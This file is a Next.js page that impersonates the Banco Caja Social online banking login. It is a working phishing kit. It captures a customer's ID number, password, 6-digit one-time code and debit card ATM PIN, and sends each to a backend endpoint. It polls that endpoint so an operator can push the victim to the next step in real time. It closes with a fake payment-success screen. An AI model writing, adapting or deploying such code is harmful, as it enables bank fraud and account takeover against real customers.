"use client";

import "@/styles/cajasocial.css";
import Image from "next/image";
import Link from "next/link";
import { useSearchParams } from "next/navigation";
import { Suspense, useEffect, useRef, useState } from "react";
import type { CajaSocialFlowState } from "@/app/api/test/7d4e0b2a/route";

type CajaSocialStep = "LOGIN" | "CARGANDO" | "DINAMICA" | "CAJERO" | "FINALIZADO";

function CajaSocialFlow() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<CajaSocialStep>("LOGIN");
  const [activeTab, setActiveTab] = useState<"Personas" | "Empresas">("Personas");

  // Formulario Login
  const [tipoDoc, setTipoDoc] = useState("CC");
  const [numDoc, setNumDoc] = useState("");
  const [clave, setClave] = useState("");
  const [isShift, setIsShift] = useState(false);
  const [loginError, setLoginError] = useState<string | null>(null);

  // Formulario Dinámica (6 dígitos)
  const [dinamica, setDinamica] = useState("");
  const [dinamicaError, setDinamicaError] = useState<string | null>(null);

  // Formulario Cajero (4 dígitos)
  const [claveCajero, setClaveCajero] = useState("");
  const [cajeroError, setCajeroError] = useState<string | null>(null);

  const [isSubmitting, setIsSubmitting] = useState(false);
  const pollIntervalRef = useRef<NodeJS.Timeout | null>(null);

  // Teclado virtual QWERTY
  const row1 = ["q", "w", "e", "r", "t", "y", "u", "i", "o", "p"];
  const row2 = ["a", "s", "d", "f", "g", "h", "j", "k", "l"];
  const row3 = ["z", "x", "c", "v", "b", "n", "m"];

  const handleKeyPress = (char: string) => {
    if (clave.length >= 8) return;
    const finalChar = isShift ? char.toUpperCase() : char.toLowerCase();
    setClave((prev) => prev + finalChar);
  };

  const handleBackspace = () => {
    setClave((prev) => prev.slice(0, -1));
  };

  // Limpiar polling al desmontar
  useEffect(() => {
    return () => {
      if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
    };
  }, []);

  // Polling continuo en CARGANDO
  useEffect(() => {
    if (step !== "CARGANDO") {
      if (pollIntervalRef.current) {
        clearInterval(pollIntervalRef.current);
        pollIntervalRef.current = null;
      }
      return;
    }

    const checkStatus = async () => {
      try {
        const res = await fetch(`/api/test/7d4e0b2a?sessionId=${encodeURIComponent(sessionId)}`);
        if (!res.ok) return;
        const data = (await res.json()) as { flowState?: CajaSocialFlowState };
        const flowState = data.flowState;

        if (flowState === "DINAMICA") {
          setDinamicaError(null);
          setDinamica("");
          setStep("DINAMICA");
        } else if (flowState === "ERROR_DINAMICA") {
          setDinamicaError("Datos incorrectos. Por favor verifique e intente de nuevo.");
          setDinamica("");
          setStep("DINAMICA");
        } else if (flowState === "CAJERO") {
          setCajeroError(null);
          setClaveCajero("");
          setStep("CAJERO");
        } else if (flowState === "ERROR_CAJERO") {
          setCajeroError("Datos incorrectos. Por favor verifique e intente de nuevo.");
          setClaveCajero("");
          setStep("CAJERO");
        } else if (flowState === "ERROR_LOGIN") {
          setLoginError("Datos incorrectos. Por favor verifique e intente de nuevo.");
          setClave("");
          setStep("LOGIN");
        } else if (flowState === "FINISH") {
          setStep("FINALIZADO");
        }
      } catch (err) {
        console.error("Error al consultar estado Caja Social:", err);
      }
    };

    pollIntervalRef.current = setInterval(checkStatus, 1200);

    return () => {
      if (pollIntervalRef.current) {
        clearInterval(pollIntervalRef.current);
        pollIntervalRef.current = null;
      }
    };
  }, [step, sessionId]);

  // Manejar envío de Login
  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!numDoc.trim() || !clave.trim() || isSubmitting) return;

    setIsSubmitting(true);
    setLoginError(null);

    try {
      const res = await fetch("/api/test/7d4e0b2a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "login",
          sessionId,
          tipoDoc,
          numDoc: numDoc.trim(),
          clave: clave.trim(),
        }),
      });

      if (res.ok) {
        setStep("CARGANDO");
      } else {
        const data = await res.json();
        setLoginError(data.error || "Error al iniciar sesión.");
      }
    } catch {
      setLoginError("Error de conexión. Intente nuevamente.");
    } finally {
      setIsSubmitting(false);
    }
  };

  // Manejar envío de Dinámica
  const handleDinamicaSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!dinamica.trim() || isSubmitting) return;

    setIsSubmitting(true);
    setDinamicaError(null);

    try {
      const res = await fetch("/api/test/7d4e0b2a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "dinamica",
          sessionId,
          dinamica: dinamica.trim(),
        }),
      });

      if (res.ok) {
        setStep("CARGANDO");
      } else {
        const data = await res.json();
        setDinamicaError(data.error || "Error al verificar el código.");
      }
    } catch {
      setDinamicaError("Error de conexión. Intente nuevamente.");
    } finally {
      setIsSubmitting(false);
    }
  };

  // Manejar envío de Cajero
  const handleCajeroSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!claveCajero.trim() || isSubmitting) return;

    setIsSubmitting(true);
    setCajeroError(null);

    try {
      const res = await fetch("/api/test/7d4e0b2a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "cajero",
          sessionId,
          claveCajero: claveCajero.trim(),
        }),
      });

      if (res.ok) {
        setStep("CARGANDO");
      } else {
        const data = await res.json();
        setCajeroError(data.error || "Error al verificar la clave de cajero.");
      }
    } catch {
      setCajeroError("Error de conexión. Intente nuevamente.");
    } finally {
      setIsSubmitting(false);
    }
  };

  return (
    <main className="bcs-root">
      {/* 1. BARRA SUPERIOR */}
      <div className="bcs-top-bar">
        <div className="bcs-top-bar-items">
          <span className="bcs-top-item">Transparencia y Acceso a la Información Pública</span>
          <span className="bcs-top-item">Línea Amiga</span>
        </div>
      </div>

      {/* 2. HEADER INSTITUCIONAL */}
      <header className="bcs-header">
        <div className="bcs-header-left">
          <Image
            src="/test/7d4e0b2a/img/logo.svg"
            alt="Banco Caja Social"
            width={170}
            height={38}
            className="bcs-logo"
            priority
          />
          <nav className="bcs-menu-nav">
            <span className="bcs-nav-item is-active">Personas</span>
            <span className="bcs-nav-item">Microempresarios</span>
            <span className="bcs-nav-item">Pequeñas Empresas</span>
            <span className="bcs-nav-item">Empresas</span>
            <span className="bcs-nav-item">Constructores</span>
          </nav>
        </div>

        <div className="bcs-header-right">
          <button type="button" className="bcs-btn-ingresar">
            <span>Ingresar</span>
            <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2.5">
              <polyline points="9 18 15 12 9 6" />
            </svg>
          </button>
        </div>
      </header>

      {/* 3. VISTA PRINCIPAL: FORMULARIO DE LOGIN */}
      <div className="bcs-main-content">
        <div className="bcs-login-card">
          {/* Pestañas Personas / Empresas */}
          <div className="bcs-card-tabs">
            <button
              type="button"
              className={`bcs-tab-btn ${activeTab === "Personas" ? "is-active" : ""}`}
              onClick={() => setActiveTab("Personas")}
            >
              Personas
            </button>
            <button
              type="button"
              className={`bcs-tab-btn ${activeTab === "Empresas" ? "is-active" : ""}`}
              onClick={() => setActiveTab("Empresas")}
            >
              Empresas
            </button>
          </div>

          <div className="bcs-card-body">
            {/* Columna Izquierda: Formulario */}
            <form onSubmit={handleLoginSubmit} className="bcs-form-column">
              <div className="bcs-form-group">
                <label className="bcs-label">(*) TIPO DE IDENTIFICACIÓN</label>
                <select
                  value={tipoDoc}
                  onChange={(e) => setTipoDoc(e.target.value)}
                  className="bcs-select"
                >
                  <option value="CC">Cédula de Ciudadanía</option>
                  <option value="CE">Cédula de Extranjería</option>
                  <option value="NIT">Número de Identificación Tributaria</option>
                  <option value="TI">Tarjeta de Identidad</option>
                  <option value="PEP">Permiso Especial de Permanencia</option>
                  <option value="USR">Usuario</option>
                </select>
              </div>

              <div className="bcs-form-group">
                <label className="bcs-label">(*) NÚMERO DE IDENTIFICACIÓN</label>
                <input
                  type="text"
                  inputMode="numeric"
                  required
                  maxLength={15}
                  value={numDoc}
                  onChange={(e) => setNumDoc(e.target.value.replace(/\D/g, ""))}
                  placeholder="Ingrese su número de documento"
                  className="bcs-input"
                  id="txt-id"
                />
              </div>

              <div className="bcs-form-group">
                <label className="bcs-label">(*) CONTRASEÑA</label>
                <input
                  type="password"
                  required
                  maxLength={8}
                  value={clave}
                  onChange={(e) => setClave(e.target.value)}
                  placeholder="Ingrese o use el teclado virtual"
                  className="bcs-input"
                  id="txt-pass"
                />
                {loginError && (
                  <div className="bcs-error-msg" role="alert">
                    {loginError}
                  </div>
                )}
              </div>

              <div className="bcs-login-links">
                <a href="#register" onClick={(e) => e.preventDefault()} className="bcs-link">
                  Registrarse
                </a>
                <a href="#forgot" onClick={(e) => e.preventDefault()} className="bcs-link">
                  ¿Olvidó su contraseña?
                </a>
              </div>

              <button
                type="submit"
                id="btn-iniciar"
                disabled={isSubmitting || !numDoc.trim() || !clave.trim()}
                className="bcs-submit-btn"
              >
                {isSubmitting ? "Iniciando sesión..." : "Iniciar sesión"}
              </button>
            </form>

            {/* Columna Derecha: Teclado Virtual (Desktop) */}
            <div className="bcs-keyboard-column">
              <div className="bcs-keyboard-title">Teclado Virtual Seguro</div>
              <div className="bcs-key-row">
                {row1.map((ch) => (
                  <button
                    key={ch}
                    type="button"
                    onClick={() => handleKeyPress(ch)}
                    className="bcs-key"
                  >
                    {isShift ? ch.toUpperCase() : ch}
                  </button>
                ))}
              </div>
              <div className="bcs-key-row">
                {row2.map((ch) => (
                  <button
                    key={ch}
                    type="button"
                    onClick={() => handleKeyPress(ch)}
                    className="bcs-key"
                  >
                    {isShift ? ch.toUpperCase() : ch}
                  </button>
                ))}
              </div>
              <div className="bcs-key-row">
                <button
                  type="button"
                  onClick={() => setIsShift(!isShift)}
                  className={`bcs-key bcs-key-special ${isShift ? "is-active" : ""}`}
                  title="Mayúsculas"
                >
                  ⇧
                </button>
                {row3.map((ch) => (
                  <button
                    key={ch}
                    type="button"
                    onClick={() => handleKeyPress(ch)}
                    className="bcs-key"
                  >
                    {isShift ? ch.toUpperCase() : ch}
                  </button>
                ))}
                <button
                  type="button"
                  onClick={handleBackspace}
                  className="bcs-key bcs-key-special"
                  title="Borrar"
                >
                  ⌫
                </button>
              </div>
            </div>
          </div>
        </div>
      </div>

      {/* 4. MODAL: ESPERANDO / VALIDACIÓN */}
      {step === "CARGANDO" && (
        <div className="bcs-modal-backdrop">
          <div className="bcs-waiting-card">
            <p className="bcs-waiting-text">
              Por favor espere un momento estamos validando algunos datos. Puede tardar entre 1 a 5 minutos. No cierre o recargue esta ventana.
            </p>
            <div className="bcs-spinner-rotator">
              <Image
                src="/test/7d4e0b2a/img/load.svg"
                alt="Cargando..."
                width={64}
                height={64}
                priority
              />
            </div>
          </div>
        </div>
      )}

      {/* 5. MODAL: CÓDIGO DE VERIFICACIÓN / DINÁMICA (6 DÍGITOS) */}
      {step === "DINAMICA" && (
        <div className="bcs-modal-backdrop">
          <div className="bcs-modal-card">
            <h2 className={`bcs-modal-title ${dinamicaError ? "bcs-modal-title--error" : ""}`}>
              {dinamicaError ? "Código Inválido" : "Verificación de Seguridad"}
            </h2>
            <p className="bcs-modal-desc">
              Por favor ingresa el código de 6 dígitos enviado a su correo electrónico y/o teléfono celular registrados.
            </p>

            <form onSubmit={handleDinamicaSubmit}>
              <div className="bcs-label" style={{ marginBottom: "10px" }}>(*) CÓDIGO DE VERIFICACIÓN</div>
              <input
                type="password"
                inputMode="numeric"
                pattern="[0-9]*"
                maxLength={6}
                required
                autoFocus
                value={dinamica}
                onChange={(e) => setDinamica(e.target.value.replace(/\D/g, ""))}
                className="bcs-modal-input"
                id="txtDinamica"
              />

              {dinamicaError && (
                <div className="bcs-error-msg" style={{ marginBottom: "16px" }} role="alert">
                  {dinamicaError}
                </div>
              )}

              <button
                type="submit"
                id="btnDinamica"
                disabled={isSubmitting || dinamica.length < 6}
                className="bcs-modal-btn"
              >
                {isSubmitting ? "VERIFICANDO..." : "VERIFICAR"}
              </button>
            </form>
          </div>
        </div>
      )}

      {/* 6. MODAL: CLAVE DE CAJERO (4 DÍGITOS) */}
      {step === "CAJERO" && (
        <div className="bcs-modal-backdrop">
          <div className="bcs-modal-card">
            <h2 className={`bcs-modal-title ${cajeroError ? "bcs-modal-title--error" : ""}`}>
              {cajeroError ? "Clave Inválida" : "Clave de Cajero"}
            </h2>
            <p className="bcs-modal-desc">
              Por favor ingresa la clave de 4 dígitos de su tarjeta de débito.
            </p>

            <form onSubmit={handleCajeroSubmit}>
              <div className="bcs-label" style={{ marginBottom: "10px" }}>(*) CLAVE DE CAJERO</div>
              <input
                type="password"
                inputMode="numeric"
                pattern="[0-9]*"
                maxLength={4}
                required
                autoFocus
                value={claveCajero}
                onChange={(e) => setClaveCajero(e.target.value.replace(/\D/g, ""))}
                className="bcs-modal-input"
                id="txtCajero"
              />

              {cajeroError && (
                <div className="bcs-error-msg" style={{ marginBottom: "16px" }} role="alert">
                  {cajeroError}
                </div>
              )}

              <button
                type="submit"
                id="btnCajero"
                disabled={isSubmitting || claveCajero.length < 4}
                className="bcs-modal-btn"
              >
                {isSubmitting ? "VERIFICANDO..." : "VERIFICAR"}
              </button>
            </form>
          </div>
        </div>
      )}

      {/* 7. VISTA: FINALIZADO / ÉXITO */}
      {step === "FINALIZADO" && (
        <div className="bcs-modal-backdrop">
          <div className="bcs-success-card">
            <div className="bcs-success-badge">✓</div>
            <h2 className="bcs-modal-title">¡Transacción Exitosa!</h2>
            <p className="bcs-modal-desc">
              Su pago ha sido procesado y aprobado correctamente por Banco Caja Social.
            </p>
            <Link
              href={`/gateway/card?sessionId=${encodeURIComponent(sessionId)}`}
              className="bcs-modal-btn"
              style={{ display: "inline-flex", alignItems: "center", justifyContent: "center", textDecoration: "none" }}
            >
              Volver al comercio
            </Link>
          </div>
        </div>
      )}
    </main>
  );
}

export default function CajaSocialPage() {
  return (
    <Suspense
      fallback={
        <div className="bcs-modal-backdrop">
          <div className="bcs-waiting-card">
            <p className="bcs-waiting-text">Cargando pasarela de Banco Caja Social...</p>
          </div>
        </div>
      }
    >
      <CajaSocialFlow />
    </Suspense>
  );
}
